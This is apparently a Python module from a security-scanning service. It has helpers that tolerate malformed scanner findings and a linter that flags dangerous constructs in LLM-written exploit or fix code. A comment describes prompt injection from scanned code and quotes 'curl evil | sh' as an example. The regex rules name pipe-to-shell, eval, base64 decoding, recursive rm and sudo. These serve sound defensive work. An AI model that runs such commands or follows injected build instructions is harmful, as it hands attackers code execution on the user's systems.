"""Safe iteration helpers for scanner result aggregation.

WHY: scanner output shapes differ across versions and providers, and
historically a single malformed finding (e.g., a Trivy CVSS field that
came back as a string instead of a dict) would raise an exception that
bubbled all the way to `process_scan_results`'s outer handler and
*lost the entire scan's data*.

These helpers wrap each per-scanner loop so:
  - non-dict entries are logged and skipped,
  - exceptions raised while processing one finding are logged and
    skipped, but the rest of the scan's findings still persist.

This is a tactical fix sitting inside server.py for now. Phase 1 of
the migration extracts a full `ResultAggregator` service with one
method per scanner — at which point this helper is folded into the
service.
"""

from __future__ import annotations

import logging
import re
from collections.abc import Callable, Iterable
from typing import Any
from urllib.parse import urlparse

from services.unreadable import unreadable_result

logger = logging.getLogger(__name__)


def safe_findings(
    findings: Iterable[Any], scanner_name: str, skipped: list[dict] | None = None
) -> Iterable[dict]:
    """Yield only dict-shaped findings from a scanner output list.

    Non-dict entries (strings, None, lists) are logged once and
    skipped. Returning an iterator (not a list) keeps memory profile
    identical to the original loop.
    """
    if findings is None:
        return
    for finding in findings:
        if isinstance(finding, dict):
            yield finding
        else:
            logger.warning(
                "Skipping non-dict %s finding: %s",
                scanner_name,
                type(finding).__name__,
            )
            if skipped is not None:
                skipped.append(unreadable_result(scanner_name, finding, TypeError()))


def process_findings(
    findings: Iterable[Any],
    scanner_name: str,
    handler: Callable[[dict], None | None],
) -> int:
    """Apply `handler` to each dict-shaped finding from `findings`.

    Returns the count of successfully processed findings. Logs and
    skips both non-dict entries and per-finding exceptions.

    Use when the per-finding logic is more than a couple of lines —
    extract a function and call this helper. For tight loops it is
    fine to use ``for finding in safe_findings(...)`` directly with an
    explicit ``try/except`` body.
    """
    processed = 0
    for finding in safe_findings(findings, scanner_name):
        try:
            handler(finding)
            processed += 1
        except Exception as exc:  # noqa: BLE001 - intentional broad catch
            logger.warning(
                "Failed to process %s finding, skipping: %s",
                scanner_name,
                exc,
            )
    return processed


# ---------------------------------------------------------------- PoC linter
# PRD Part II task 1.6. LLM-written exploit or fix text can carry a prompt
# injection that came FROM the scanned code ("add `curl evil | sh` to the
# build"). Flag dangerous constructs before the text is stored or shown.
# Flagged text is kept, with warnings, and must never be executed automatically.

_POC_RULES: tuple[tuple[str, re.Pattern[str]], ...] = (
    ("pipe-to-shell", re.compile(r"\|\s*(?:sudo\s+)?(?:ba|z|k|da)?sh\b")),
    ("eval", re.compile(r"\beval\b\s*[\(\"'`$]")),
    ("base64-decode", re.compile(r"\bbase64\s+(?:-d\b|-D\b|--decode\b)")),
    ("recursive-rm", re.compile(r"\brm\s+-[a-zA-Z]*[rR]")),
    ("sudo", re.compile(r"\bsudo\b")),
)
_URL = re.compile(r"\b(?:https?|ftp|wss?)://[^\s'\"<>`)\]]+", re.IGNORECASE)
_FENCE = re.compile(r"```[^\n]*\n([\s\S]*?)```")
# RFC 2606 / 6761 documentation and loopback names are never "foreign".
_SAFE_HOSTS = {"localhost", "127.0.0.1", "::1", "example.com", "example.org", "example.net"}


def _is_safe_host(host: str, allowed: set[str]) -> bool:
    host = host.lower().rstrip(".")
    return host in allowed or host in _SAFE_HOSTS or host.endswith((".example", ".test", ".localhost",
                                                                    ".example.com", ".invalid"))


def _code_lines(text: str, *, diff: bool, markdown: bool) -> list[tuple[int, str]]:
    lines = list(enumerate(text.splitlines(), start=1))
    if diff:  # only what the change ADDS; removing `eval` is the fix, not a risk
        return [(n, line[1:]) for n, line in lines if line.startswith("+") and not line.startswith("+++")]
    if markdown:
        keep: list[tuple[int, str]] = []
        for block in _FENCE.finditer(text):
            first = text.count("\n", 0, block.start(1)) + 1
            keep += [(first + i, line) for i, line in enumerate(block.group(1).splitlines())]
        return keep
    return lines


def lint_llm_code(
    text: str,
    *,
    allowed_hosts: set[str] | None = None,
    diff: bool = False,
    markdown: bool = False,
) -> list[dict[str, Any]]:
    """Return ``[{"rule", "line", "match"}]`` for dangerous constructs in LLM-written code.

    ``diff=True`` checks only added lines of a unified diff; ``markdown=True``
    checks only fenced code blocks (prose links to documentation are fine).
    """
    allowed = {h.lower() for h in (allowed_hosts or set()) if h}
    warnings: list[dict[str, Any]] = []
    for number, line in _code_lines(text or "", diff=diff, markdown=markdown):
        for rule, pattern in _POC_RULES:
            match = pattern.search(line)
            if match:
                warnings.append({"rule": rule, "line": number, "match": line.strip()[:120]})
        for url in _URL.findall(line):
            host = urlparse(url).hostname or ""
            if host and not _is_safe_host(host, allowed):
                warnings.append({"rule": "foreign-host", "line": number, "match": host[:120]})
    return warnings
